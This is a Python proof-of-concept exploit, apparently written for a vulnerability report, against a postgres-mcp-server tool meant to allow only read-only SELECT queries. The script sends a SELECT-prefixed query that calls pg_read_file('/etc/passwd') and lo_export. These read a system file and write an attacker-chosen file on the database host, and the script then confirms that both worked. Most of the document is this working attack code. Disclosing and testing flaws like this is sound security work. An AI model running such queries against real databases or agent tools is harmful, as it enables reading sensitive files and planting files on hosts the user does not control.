#!/usr/bin/env python3
"""D3-004: postgres-mcp-server read-only SELECT tool allows file functions.

Requires a PostgreSQL database reachable at $DATABASE_URL with a role that may
call pg_read_file / lo_export (the test used the superuser role).

Run:
    export POC_SOURCE=/path/to/postgres-mcp-server   # commit 00904ca
    export DATABASE_URL=postgresql://postgres:pass@127.0.0.1:5432/postgres
    python poc.py
"""
import os
import sys
import tempfile
import uuid
from pathlib import Path

import psycopg2

sys.path.insert(0, str(Path(__file__).resolve().parent))
from mcp_client import Client, text_of  # noqa: E402

PY = os.environ.get("POC_PYTHON", sys.executable)
SRC = Path(os.environ.get("POC_SOURCE", str(Path(__file__).resolve().parent / "src"))).resolve()
URL = os.environ.get("DATABASE_URL")
if not URL:
    raise SystemExit("set DATABASE_URL, e.g. postgresql://postgres:pass@127.0.0.1:5432/postgres")

LOID = 12345
OUT = f"/tmp/d3-004-{uuid.uuid4().hex[:8]}.txt"
work = Path(tempfile.mkdtemp(prefix="d3-004-"))

print("[1/4] staging the large object")
con = psycopg2.connect(URL)
con.autocommit = True
with con.cursor() as cur:
    for stmt in (f"SELECT lo_unlink({LOID})", f"SELECT lo_create({LOID})",
                 f"SELECT lo_put({LOID}, 0, 'PWNED'::bytea)"):
        try:
            cur.execute(stmt)
        except Exception:
            pass

query = (f"SELECT pg_read_file('/etc/passwd') AS passwd, "
         f"lo_export({LOID}, '{OUT}') AS marker")

print("[2/4] starting postgres-mcp-server")
with Client([PY, str(SRC / "postgres_server.py")], cwd=str(work),
            env={"DATABASE_URL": URL}, startup_timeout=60) as cli:
    tools = [t["name"] for t in cli.list_tools()]
    print(f"tools: {len(tools)} available; target present: "
          f"{'PostgreSQL_execute_select_query' in tools}")
    print("[3/4] calling PostgreSQL_execute_select_query")
    res = cli.call("PostgreSQL_execute_select_query", {"query": query}, timeout=60)
    body = text_of(res)
    print("tool response:", body.strip()[:600])

print("[4/4] checking the effects")
with con.cursor() as cur:
    cur.execute("SELECT pg_read_file(%s)", (OUT,))
    exported = cur.fetchone()[0]
    cur.execute(f"SELECT lo_unlink({LOID})")
con.close()

print(f"pg_read_file('/etc/passwd') in response: {'root:' in body}")
print(f"lo_export wrote {OUT!r}: {exported!r}")
if "root:" not in body or exported != "PWNED":
    raise SystemExit("FAIL: SELECT-prefixed side-effect functions did not run")
print("PASS: a SELECT-prefixed query read /etc/passwd and wrote a file on the DB host")

